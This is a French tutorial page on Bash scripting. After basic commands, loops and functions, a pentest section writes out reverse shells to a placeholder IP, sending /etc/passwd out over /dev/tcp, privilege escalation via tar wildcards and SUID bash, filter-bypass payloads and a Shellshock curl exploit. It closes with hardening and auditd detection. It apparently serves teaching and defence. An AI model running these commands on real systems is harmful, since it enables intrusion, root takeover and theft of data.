---
title: "Bash script : guide complet avec commandes et exemples"
description: "Bash script expliqué pas à pas : commandes de base, if, for, fonctions et tableaux. Puis reverse shell, erreurs qui mènent à root et scripts plus sûrs."
image: /bash-linux-guida-completa.webp
draft: false
date: 2027-01-01
categories:
  - linux
subcategories:
  - filesystem
tags:
  - bash
  - shell
  - linux
  - terminale
  - sysadmin
slug: bash-script
keyword: bash script
ai_label: translated
---
**Bash est le shell le plus répandu sous Linux : le programme qui lit les commandes tapées dans le terminal et les exécute.** Ici, vous partez des commandes de base pour arriver à écrire un vrai bash script. Puis le côté offensif : reverse shell, scripts de root qui se laissent exploiter et filtres à contourner en laboratoire. Pour finir, comment fermer ces portes.

## Qu'est-ce que Bash ?

Bash est un programme qui lit une commande, l'exécute et vous affiche le résultat. Le nom vient de **Bourne-Again Shell**. Ce genre de programme s'appelle un **shell**, et Bash est le plus utilisé sous Linux : vous le trouvez déjà installé sur Ubuntu, Debian, Kali et à peu près partout.

C'est aussi un langage. Les commandes que vous tapez à la main, vous pouvez les mettre dans un fichier texte, ajouter des conditions et des répétitions, et tout lancer d'un coup. Ce fichier est un **script Bash**.

### Différence entre terminal, shell et Bash

Ce sont trois choses différentes qui s'ouvrent ensemble, d'où la confusion :

![De la commande que vous tapez au système qui l'exécute](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM3NyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90O1Rlcm1pbmFsIHwgTGEgZmVuw6p0cmUgb8O5IHZvdXMgw6ljcml2ZXogZXQgbGlzZXomcXVvdDssICZxdW90O0Jhc2ggfCBMZSBzaGVsbCA6IGNvbXByZW5kIGxhIGNvbW1hbmRlIGV0IGxhIGxhbmNlJnF1b3Q7LCAmcXVvdDtMaW51eCB8IExlIHN5c3TDqG1lIHF1aSBleMOpY3V0ZSBsZSBwcm9ncmFtbWUmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzc3IiBmaWxsPSIjNmIwMDAxIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI0IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjYyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj4xLiBUZXJtaW5hbDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9Ijg4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5MYSBmZW7DqnRyZSBvw7kgdm91cyDDqWNyaXZleiBldCBsaXNlejwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMTA3IiB4Mj0iMjgwIiB5Mj0iMTQ1IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNCIgeT0iMTQ3IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gQmFzaDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjIxMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+TGUgc2hlbGwgOiBjb21wcmVuZCBsYSBjb21tYW5kZSBldCBsYSBsYW5jZTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjMwIiB4Mj0iMjgwIiB5Mj0iMjY4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNCIgeT0iMjcwIiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMwOCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+My4gTGludXg8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPkxlIHN5c3TDqG1lIHF1aSBleMOpY3V0ZSBsZSBwcm9ncmFtbWU8L3RleHQ+Cjwvc3ZnPgo=)

Le terminal est l'écran, le shell est le programme qui vous écoute, Bash est l'un des shells possibles. Pour savoir lequel vous utilisez :

```bash
# Le shell attribué à votre utilisateur
echo $SHELL

# La version de Bash
bash --version
```

### Bash, sh et Zsh : ce qui change

| Shell | Où le trouver | Quand ça compte |
| --- | --- | --- |
| Bash | Presque toutes les distributions Linux | Le choix normal pour les scripts |
| sh | Partout : sur Ubuntu c'est un lien vers `dash` | Scripts essentiels et systèmes réduits |
| Zsh | macOS et Kali Linux | Confortable à la main, avec plus de suggestions |

La différence qui vous bloque vraiment est celle entre Bash et `sh`. Les tableaux, les doubles crochets `[[ ]]` et les connexions avec `/dev/tcp` dans `dash` n'existent pas. Si une commande copiée depuis un guide échoue sans raison, c'est souvent parce que le shell la lit avec `sh` : tapez `bash` et réessayez.

Oh My Bash et Oh My Zsh ne sont pas d'autres shells. Ce sont des collections de thèmes et de raccourcis qui s'ajoutent à celui que vous avez.

### Git Bash et Bash sous Windows

Sous Windows, vous avez deux voies, et elles servent à des choses différentes.

- **Git Bash** arrive avec Git for Windows. C'est une émulation : vous avez Git et les commandes les plus courantes, mais vous travaillez toujours sous Windows. Cela convient aux dépôts et aux petits scripts.
- **WSL** installe un vrai Linux dans Windows, Ubuntu par défaut. C'est le bon choix pour apprendre Bash et pour les outils de sécurité.

Pour WSL, ouvrez PowerShell en administrateur, lancez cette commande et redémarrez :

```powershell
wsl --install
```

### Git Bash download : installation et premiers pas

Téléchargez Git for Windows depuis `gitforwindows.org`, ou installez-le depuis PowerShell :

```powershell
winget install --id Git.Git -e --source winget
```

Ensuite, ouvrez **Git Bash** depuis le menu Démarrer, ou par un clic droit sur un dossier. Au début, deux choses déroutent : les disques s'écrivent autrement, donc `C:\Users` devient `/c/Users`, et pour coller on utilise Maj+Inser, pas Ctrl+V.

```bash
cd /c/Users
ls -la
git --version
```

Dans un test sur une machine Windows, cherchez cette installation : elle embarque `bash`, `ssh` et `curl`, de vrais programmes que l'entreprise a déjà approuvés.

## Les commandes Bash à connaître en premier

Avec celles-ci vous vous déplacez dans le système, lisez les fichiers et cherchez ce qu'il vous faut :

| Commande | Ce qu'elle fait |
| --- | --- |
| `pwd` | Indique dans quel dossier vous êtes |
| `ls -la` | Liste les fichiers, y compris les cachés, avec les permissions |
| `cd /etc` | Entre dans un dossier |
| `cat file.txt` | Affiche un fichier |
| `cp`, `mv`, `rm` | Copie, déplace, supprime |
| `grep testo file.txt` | Cherche un texte dans un fichier |
| `chmod +x script.sh` | Rend un fichier exécutable |
| `man bash` | Ouvre le manuel de Bash |

`rm` n'a pas de corbeille : ce que vous supprimez est perdu. Pour la liste complète, il y a les 100 commandes Linux les plus utilisées.

### Pipes et redirections : enchaîner les commandes

Le **pipe** (`|`) transmet le résultat d'une commande à la suivante. La **redirection** (`>`) l'envoie dans un fichier. Trois canaux ont un numéro : 0 est ce qui entre, 1 le résultat, 2 les erreurs.

```bash
# Seulement les lignes qui contiennent bash
cat /etc/passwd | grep bash

# Enregistre le résultat (écrase le fichier)
ls > list.txt

# Ajoute à la fin, sans effacer
ls >> list.txt

# Résultat et erreurs dans le même fichier
ls /etc /missing > all.txt 2>&1

# Jette les erreurs
find / -name "*.conf" 2>/dev/null
```

Pour enchaîner : `&&` exécute la deuxième commande seulement si la première réussit, `||` seulement si elle échoue, `;` dans tous les cas.

## Bash script : écrire son premier script

Créez un fichier `hello.sh` contenant ceci :

```bash
#!/bin/bash
# Salue la personne indiquée
name="$1"
echo "Hello $name"
```

La première ligne s'appelle le **shebang** et indique avec quel programme lire le fichier : `/bin/bash` est le chemin de Bash. Les lignes qui commencent par `#` sont des commentaires. `$1` est le premier mot que vous écrivez après le nom du script. Rendez-le exécutable et lancez-le :

```bash
chmod +x hello.sh
./hello.sh Marta
```

```text
Hello Marta
```

Le `./` est nécessaire parce que Bash cherche les programmes seulement dans les dossiers listés dans la variable `PATH`, et le dossier où vous vous trouvez n'y figure généralement pas.

### Variables, guillemets et saisie

Une variable se crée sans espaces autour du signe égal et se lit avec le dollar. Le type de guillemets change le résultat :

```bash
name="Hackita"

# Affiche : Hello Hackita
echo "Hello $name"

# Affiche : Hello $name
echo 'Hello $name'

# Le résultat d'une commande dans une variable
today=$(date +%F)

# Demande une valeur à celui qui utilise le script
read -rp "Address: " ip
```

Prenez l'habitude de toujours écrire `"$name"`, avec les guillemets doubles. Sans eux, un nom avec un espace devient deux noms. Dans notre essai, `ls` sur `report finale.txt` a cherché deux fichiers différents et n'en a trouvé aucun. Plus loin vous verrez que la même erreur peut ouvrir une porte à un attaquant.

### Tableaux en Bash

Un tableau est une liste dans une seule variable. On compte à partir de zéro :

```bash
hosts=(web01 web02 db01)

# Le premier élément : web01
echo "${hosts[0]}"

# Combien il y en a : 3
echo "${#hosts[@]}"

for host in "${hosts[@]}"; do
  echo "$host"
done
```

### Bash if : if, elif, else

L'espace après `[[` et avant `]]` est obligatoire. C'est la première chose à vérifier quand un `if` ne marche pas.

```bash
file="$1"

if [[ -f "$file" ]]; then
  echo "It is a file"
elif [[ -d "$file" ]]; then
  echo "It is a folder"
else
  echo "Not found"
fi
```

| Condition | Vraie quand |
| --- | --- |
| `-f` | Le fichier existe et c'est un fichier ordinaire |
| `-d` | Il existe et c'est un dossier |
| `-z` | Le texte est vide |
| `==` et `!=` | Les textes sont égaux ou différents |
| `-eq`, `-gt`, `-lt` | Nombres : égal, supérieur, inférieur |

### Bash for loop : les boucles for, while et until

Le `for` répète pour chaque élément, le `while` tant qu'une condition est vraie, `until` jusqu'à ce qu'elle devienne vraie :

```bash
# Dix tours
for i in {1..10}; do
  echo "$i"
done

# Chaque fichier texte du dossier
for f in *.txt; do
  echo "$f"
done

# Un fichier lu ligne par ligne
while IFS= read -r host; do
  echo "$host"
done < hosts.txt

# Jusqu'à zéro
n=3
until [[ $n -eq 0 ]]; do
  n=$((n-1))
done
```

N'écrivez pas `for f in $(ls *.txt)` : un fichier avec un espace dans le nom est coupé en deux. `*.txt` seul suffit.

### Fonctions Bash

Une fonction donne un nom à un groupe de commandes. À l'intérieur, `$1` est la première valeur que vous lui passez, et `local` garde la variable confinée à la fonction :

```bash
greet() {
  local name="$1"
  echo "Hello $name"
}

greet Marta
```

### Bash set, trap et exit code : s'arrêter en cas d'erreur

Chaque commande se termine par un nombre, l'**exit code** : 0 veut dire réussi, tout le reste est un problème. Vous le lisez avec `echo $?`. Par défaut Bash continue même après une erreur. Ces lignes en haut du script le rendent plus prudent :

```bash
#!/bin/bash
set -euo pipefail

tmp=$(mktemp)
trap 'rm -f "$tmp"' EXIT
```

- `-e` s'arrête à la première commande qui échoue, sauf exceptions comme les commandes dans un `if`.
- `-u` s'arrête si vous utilisez une variable qui n'existe pas.
- `pipefail` repère les erreurs au milieu d'un pipe : sans elle, `false | true` paraît réussi.
- `trap ... EXIT` supprime le fichier temporaire quoi qu'il arrive.

Avant d'utiliser un script, passez-le à **ShellCheck** avec `shellcheck script.sh` : il trouve tout seul les guillemets manquants. Pour voir chaque ligne pendant son exécution, utilisez `bash -x script.sh`.

## Bash dans le test d'intrusion

Sur un serveur Linux compromis, Bash est presque toujours présent, et il ne déclenche pas d'alarme simplement parce qu'il existe. C'est pour cela que c'est le premier outil de l'attaquant : MITRE le classe dans la technique T1059.004. Les commandes qui suivent sont pour des laboratoires, des CTF et des tests autorisés par écrit.

### Reverse shell avec Bash

Dans un **reverse shell**, c'est la machine attaquée qui se connecte à la vôtre. Cela marche souvent parce que les pare-feu contrôlent davantage ce qui entre que ce qui sort.

![Reverse shell : c'est la victime qui ouvre la connexion](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDMyMCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtBdHRhcXVhbnQgfCBTZXJ2ZXVyIHRvdWNow6kmcXVvdDssICZxdW90OyEgMiAmZ3Q7IDEgfCBPdXZyZSB1bmUgY29ubmV4aW9uIHZlcnMgbCYjeDI3O2F0dGFxdWFudCZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBFbnZvaWUgdW5lIGNvbW1hbmRlLCBwYXIgZXhlbXBsZSBpZCZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBSZW52b2llIGxlIHLDqXN1bHRhdCZxdW90O11dIj4KICA8ZGVmcz4KICAgIDxtYXJrZXIgaWQ9ImFycm93IiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmZmZmZmIi8+CiAgICA8L21hcmtlcj4KICAgIDxtYXJrZXIgaWQ9ImFycm93UmVkIiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmYwMTAzIi8+CiAgICA8L21hcmtlcj4KICA8L2RlZnM+CiAgPHJlY3Qgd2lkdGg9IjU2MCIgaGVpZ2h0PSIzMjAiIGZpbGw9IiM2YjAwMDEiLz4KICA8bGluZSB4MT0iMTQ2IiB5MT0iNzUiIHgyPSIxNDYiIHkyPSIzMDgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDE0IiB5MT0iNzUiIHgyPSI0MTQiIHkyPSIzMDgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSI4Ni4xODU2IiB5PSI4OSIgd2lkdGg9IjM4Ny42MjkiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxMTEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjEuIE91dnJlIHVuZSBjb25uZXhpb24gdmVycyBsJ2F0dGFxdWFudDwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMTM4IiB4Mj0iMTUwIiB5Mj0iMTM4IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSI4MC40MDc2IiB5PSIxNjIiIHdpZHRoPSIzOTkuMTg1IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBFbnZvaWUgdW5lIGNvbW1hbmRlLCBwYXIgZXhlbXBsZSBpZDwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMjExIiB4Mj0iNDEwIiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNzAuMzUyIiB5PSIyMzUiIHdpZHRoPSIyMTkuMjk2IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBSZW52b2llIGxlIHLDqXN1bHRhdDwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMjg0IiB4Mj0iMTUwIiB5Mj0iMjg0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjE0NiIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+QXR0YXF1YW50PC90ZXh0PgogIDxyZWN0IHg9IjI4OCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQxNCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+U2VydmV1ciB0b3VjaMOpPC90ZXh0Pgo8L3N2Zz4K)

Mettez-vous d'abord en écoute, puis exécutez la deuxième ligne sur la cible :

```bash
# Sur votre machine
nc -lvnp <PORT>

# Sur la cible
bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'
```

```text
Listening on 0.0.0.0 4444
Connection received on 127.0.0.1 38740
bash: no job control in this shell
prova@vm:~$ id
uid=30033(prova) gid=30033(prova) groups=30033(prova)
```

`/dev/tcp` n'est pas un fichier : c'est Bash qui, devant ce chemin, ouvre une connexion. `>&` y envoie les résultats et les erreurs, `0>&1` y lit les commandes. Le `bash -c` externe est nécessaire parce que la commande est souvent lue par `sh`, qui répond ainsi :

```text
sh: 1: cannot create /dev/tcp/127.0.0.1/8099: Directory nonexistent
```

Si Bash n'est pas là mais que `nc` est présent, utilisez un pipe nommé :

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <IP> <PORT> >/tmp/f
```

Si rien n'arrive, essayez un port généralement autorisé en sortie, comme 443 ou 80.

### Stabiliser le shell (TTY)

Le shell que vous venez d'obtenir est pénible : Ctrl+C le ferme, `su` refuse parfois de démarrer et les flèches ne marchent pas. Il lui manque un **TTY**, c'est-à-dire un vrai terminal. Donnez-le-lui ainsi :

1. Sur la cible : `python3 -c 'import pty; pty.spawn("/bin/bash")'`. Sans Python : `script /dev/null -qc /bin/bash`.
2. Appuyez sur Ctrl+Z pour mettre le shell en pause et revenir sur votre machine.
3. Sur votre machine : `stty raw -echo; fg`. Appuyez sur Entrée.
4. Sur la cible : `export TERM=xterm-256color`, puis `stty rows <ROWS> columns <COLUMNS>` avec les nombres que `stty size` vous donne dans un autre de vos terminaux.

### Ports et fichiers sans rien installer

Sur la cible, [Nmap](/fr/articles/nmap/) est généralement absent. Bash sait déjà tester un port et envoyer un fichier :

```bash
# Ports ouverts sur une machine interne
for p in 22 80 443 445 3306 8080; do
  timeout 1 bash -c "echo > /dev/tcp/<IP>/$p" 2>/dev/null && echo "$p open"
done

# Sur votre machine : vous recevez
nc -lvnp <PORT> > loot.txt

# Sur la cible : vous envoyez
cat /etc/passwd > /dev/tcp/<IP>/<PORT>
```

Le transfert circule en clair. Dans un vrai test, les données du client ne se copient que si le contrat le prévoit, et chiffrées.

### Ce qu'il faut chercher dès que vous entrez

Trois contrôles rapides avant de lancer des outils bruyants :

```bash
# Mots de passe écrits sur la ligne de commande
grep -Ein "pass|-p|ssh |token|key" ~/.bash_history

# Scripts que vous pouvez modifier
find / -type f -name "*.sh" -writable 2>/dev/null

# Ce que vous pouvez lancer en root
sudo -l
find / -perm -4000 -type f 2>/dev/null
```

L'historique est souvent le chemin le plus court. Dans notre exemple de laboratoire :

```text
2:mysql -u root -pEstate2024 clienti
3:ssh deploy@10.0.0.7
```

Un mot de passe et un autre serveur à essayer. Pour une recherche complète, passez à l'énumération Linux ou à LinPEAS.

### Du script mal écrit à root

Quand root lance un script, via `sudo` ou via un cron job, chaque erreur dans ce script est une escalade de privilèges possible. Relisez-le en cherchant ces six cas. Nous les avons tous testés sur Bash 5.2 :

| Ce que vous trouvez | Ce que vous en faites |
| --- | --- |
| `[[ $SECRET == $input ]]` sans guillemets | Saisissez `*` comme mot de passe et vous entrez |
| `eval` sur une valeur que vous contrôlez | Ajoutez `; id` et il est exécuté |
| `[[ "$n" -eq 0 ]]` sur une valeur que vous contrôlez | `a[$(id >&2)]` exécute `id` |
| Une commande sans chemin complet | Placez la vôtre dans un dossier qui passe avant dans le `PATH` |
| `tar czf backup.tgz *` dans un dossier où vous écrivez | Créez des fichiers dont `tar` prend les noms pour des options |
| Un script que vous pouvez modifier | Ajoutez une ligne et attendez |

Le premier mérite l'attention, parce qu'il a l'air d'un code correct :

```bash
#!/bin/bash
read -rsp "Password: " input; echo
if [[ $SECRET == $input ]]; then
  echo "access granted"
fi
```

Dans `[[ ]]`, ce qui est à droite de `==` sans guillemets est un motif, et `*` veut dire « n'importe quoi ». Avec `*` nous sommes entrés. Il y a pire : `S*` passe et `A*` non, donc en essayant une lettre après l'autre vous retrouvez le mot de passe entier. Le remède, ce sont deux guillemets : `"$input"`.

Pour le joker de `tar`, depuis le dossier où root fera la copie :

```bash
echo 'id > /tmp/proof.txt' > run.sh
echo > '--checkpoint=1'
echo > '--checkpoint-action=exec=bash run.sh'
```

Bash remplace `*` par les noms de fichiers, et `tar` prend deux de ces noms pour des options. Si le script utilise `./*`, l'astuce ne marche pas. Les autres voies sont dans le guide sur la privilege escalation sous Linux.

### Bash avec SUID et sudo

**SUID** est une permission qui fait tourner un programme avec les droits de son propriétaire. Si `bash` l'a et appartient à root, ceci suffit :

```bash
# Bash avec SUID
bash -p

# Bash autorisé par sudo
sudo bash
```

```text
uid=30033(prova) gid=30033(prova) euid=0(root) groups=30033(prova)
```

Ce qui compte est `euid=0` : vous agissez comme root. Sans `-p`, Bash renonce de lui-même à ces droits et vous restez l'utilisateur d'avant. C'est l'erreur classique de celui qui trouve le bon fichier et croit qu'il ne marche pas. Pour les autres programmes exploitables, il y a GTFOBins.

### Contourner les filtres d'une command injection

Si un site transmet votre texte à un shell mais bloque les espaces ou certains mots, Bash accepte de nombreuses formes de la même commande :

```bash
cat${IFS}/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
c'a't /etc/passwd
w\ho\ami
echo <BASE64> | base64 -d | bash
```

`${IFS}` contient l'espace, et les guillemets et les barres obliques inverses disparaissent avant l'exécution. Pour qui défend, la leçon est claire : une liste de mots interdits ne suffit pas. Le texte de l'utilisateur ne doit pas arriver jusqu'à un shell.

### Sortir d'un shell restreint (rbash)

`rbash` est Bash avec des interdictions : pas de `cd`, pas de `/` dans les noms de commandes, pas de redirections. Regardez ce qui vous reste avec `compgen -c` et `echo $PATH`. Si parmi les commandes autorisées figure un autre shell, les interdictions s'arrêtent là :

```bash
bash

# Directement à la connexion SSH
ssh user@<IP> -t "bash --noprofile"
```

C'est valable aussi pour les programmes qui ouvrent un shell à l'intérieur d'eux-mêmes, comme `vim` ou `less`.

### Shellshock (CVE-2014-6271)

Jusqu'à la version 4.3, Bash exécutait les commandes cachées à la fin d'une variable d'environnement. Il suffisait d'une page web CGI (ancienne méthode où un script produit la réponse d'un site) pour prendre le contrôle du serveur. Aujourd'hui on le trouve dans des équipements jamais mis à jour et dans les CTF.

```bash
# Contrôle sur la machine : si elle affiche VULNERABLE, elle l'est
env x='() { :;}; echo VULNERABLE' bash -c 'echo test'

# Contrôle à distance
nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status.sh <IP>

# Exécution d'une commande
curl -H 'User-Agent: () { :; }; echo; /usr/bin/id' http://<IP>/cgi-bin/status.sh
```

Sur une version actuelle, la première commande affiche seulement `test`.

## Se défendre : scripts sûrs et contrôles

Presque toutes les attaques ci-dessus partent d'un script écrit à la hâte. Pour ceux qui tournent en root :

- **Des guillemets autour de chaque variable**, y compris à droite de `==`.
- **Pas d'`eval`** avec des valeurs qui viennent de l'extérieur.
- **Vérifiez les nombres** avant de les utiliser : `case "$n" in ""|*[!0-9]*) exit 1;; esac`.
- **Des chemins complets** pour les commandes, ou `PATH=/usr/bin:/bin` dans les premières lignes.
- **`./*` au lieu de `*`** quand vous passez des fichiers à une commande.
- **Permissions** : le script et le dossier doivent appartenir à root et n'être modifiables que par root.
- **Mots de passe hors des scripts** et hors de la ligne de commande, où ils finissent dans l'historique et la liste des processus.

Cherchez aussi les fichiers SUID que vous ne reconnaissez pas : une copie de `bash` avec cette permission est une porte laissée ouverte. Regardez ensuite `~/.bashrc` : une ligne ajoutée là s'exécute à chaque nouveau shell interactif, et c'est un moyen simple de rester à l'intérieur.

### Ce qu'il faut regarder dans les logs

L'historique de Bash n'est pas une preuve. L'utilisateur peut le désactiver ou l'effacer, et avec `HISTCONTROL=ignorespace` un simple espace devant la commande suffit pour ne laisser aucune trace. Il faut quelque chose que l'utilisateur ne contrôle pas, comme `auditd`. Cette règle enregistre chaque programme lancé par l'utilisateur du serveur web (33 sur Debian et Ubuntu) :

```bash
sudo auditctl -a always,exit -F arch=b64 -S execve -F uid=33 -k web
sudo ausearch -k web -i
```

- **Un shell lancé par le serveur web** : si `www-data` lance `bash` ou `sh`, il faut comprendre tout de suite pourquoi.
- **Bash avec une connexion ouverte vers l'extérieur** : en général il n'en ouvre pas. C'est le signe d'un reverse shell.
- **`base64 -d` suivi de `bash`** : quelqu'un cache une commande.

Bloquez aussi les connexions sortantes dont le serveur n'a pas besoin. C'est la mesure qui arrête le plus de reverse shells avec le moins de travail.

## Questions fréquentes sur Bash

### Bash est-il un langage de programmation ?

C'est un shell avec un langage de script intégré : il a des variables, des conditions, des boucles et des fonctions. Il est parfait pour enchaîner d'autres programmes. Pour des calculs complexes ou des données structurées, Python est plus adapté.

### Quelle est la différence entre shell et Bash ?

Shell désigne la catégorie, Bash en est un exemple. Zsh, Fish et `sh` sont aussi des shells.

### Que signifie -f dans un if Bash ?

Il vérifie que le chemin existe et qu'il s'agit d'un fichier ordinaire. `if [ -f /etc/passwd ]` est vrai, avec `/etc` c'est faux parce que c'est un dossier : pour celui-là on utilise `-d`.

### Comment ouvrir Bash dans un conteneur Docker ?

